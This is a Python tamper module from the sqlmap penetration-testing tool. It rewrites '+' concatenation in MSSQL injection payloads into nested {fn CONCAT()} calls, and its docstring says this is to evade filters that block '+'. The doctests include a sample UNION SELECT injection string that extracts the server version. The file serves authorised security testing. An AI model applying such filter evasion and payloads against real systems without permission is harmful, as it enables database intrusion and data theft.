#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import os
import re

from lib.core.common import singleTimeWarnMessage
from lib.core.common import maskNested
from lib.core.common import zeroDepthSearch
from lib.core.compat import xrange
from lib.core.enums import DBMS
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGHEST

def dependencies():
    singleTimeWarnMessage("tamper script '%s' is only meant to be run against %s" % (os.path.basename(__file__).split(".")[0], DBMS.MSSQL))

def tamper(payload, **kwargs):
    """
    Replaces plus operator ('+') with (MsSQL) ODBC function {fn CONCAT()} counterpart

    Tested against:
        * Microsoft SQL Server 2008

    Requirement:
        * Microsoft SQL Server 2008+

    Notes:
        * Useful in case ('+') character is filtered
        * https://msdn.microsoft.com/en-us/library/bb630290.aspx

    >>> tamper('SELECT CHAR(113)+CHAR(114)+CHAR(115) FROM DUAL')
    'SELECT {fn CONCAT({fn CONCAT(CHAR(113),CHAR(114))},CHAR(115))} FROM DUAL'

    >>> tamper('1 UNION ALL SELECT NULL,NULL,CHAR(113)+CHAR(118)+CHAR(112)+CHAR(112)+CHAR(113)+ISNULL(CAST(@@VERSION AS NVARCHAR(4000)),CHAR(32))+CHAR(113)+CHAR(112)+CHAR(107)+CHAR(112)+CHAR(113)-- qtfe')
    '1 UNION ALL SELECT NULL,NULL,{fn CONCAT({fn CONCAT({fn CONCAT({fn CONCAT({fn CONCAT({fn CONCAT({fn CONCAT({fn CONCAT({fn CONCAT({fn CONCAT(CHAR(113),CHAR(118))},CHAR(112))},CHAR(112))},CHAR(113))},ISNULL(CAST(@@VERSION AS NVARCHAR(4000)),CHAR(32)))},CHAR(113))},CHAR(112))},CHAR(107))},CHAR(112))},CHAR(113))}-- qtfe'
    """

    retVal = payload

    if payload:
        pos = 0

        while True:
            match = re.compile(r"(?:'[^']+'|CHAR\(\d+\))\+").search(retVal, pos)

            if not match:
                break

            # Note: longest concatenation that is a complete expression (e.g. payload can have multiple of those)
            masked = re.sub(r"\(_*\)", lambda match: "%s_" % ('?' * (len(match.group(0)) - 1)), maskNested(retVal[match.start():]))
            limit = match.start() + len(re.search(r"\A[^(), ]*", masked).group(0))
            ends = [_.end() for _ in re.compile(r"(?<=\+)(?:'[^']+'|CHAR\(\d+\))").finditer(retVal, match.end(), limit) if masked[_.end() - match.start() - 1] != '?']

            if ends:
                part = retVal[match.start():ends[-1]]
            else:
                pos = match.end()
                continue

            parts = []
            last = 0

            for index in zeroDepthSearch(part, '+'):
                parts.append(part[last:index].strip('+'))
                last = index

            parts.append(part[last:].strip('+'))
            replacement = parts[0]

            for i in xrange(1, len(parts)):
                replacement = "{fn CONCAT(%s,%s)}" % (replacement, parts[i])

            retVal = "%s%s%s" % (retVal[:match.start()], replacement, retVal[ends[-1]:])

    return retVal
